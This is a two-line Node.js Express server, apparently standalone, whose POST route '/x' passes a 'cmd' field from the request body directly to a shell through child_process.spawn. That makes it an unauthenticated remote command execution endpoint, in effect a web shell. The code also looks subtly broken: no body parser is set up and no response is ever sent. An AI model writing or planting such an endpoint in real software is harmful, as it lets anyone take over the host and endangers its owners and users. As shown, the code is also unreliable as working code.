const express = require("express"); const cp = require("child_process"); const app = express();
app.post("/x", (req, res) => { cp.spawn("sh", ["-c"].concat(req.body.cmd)); });
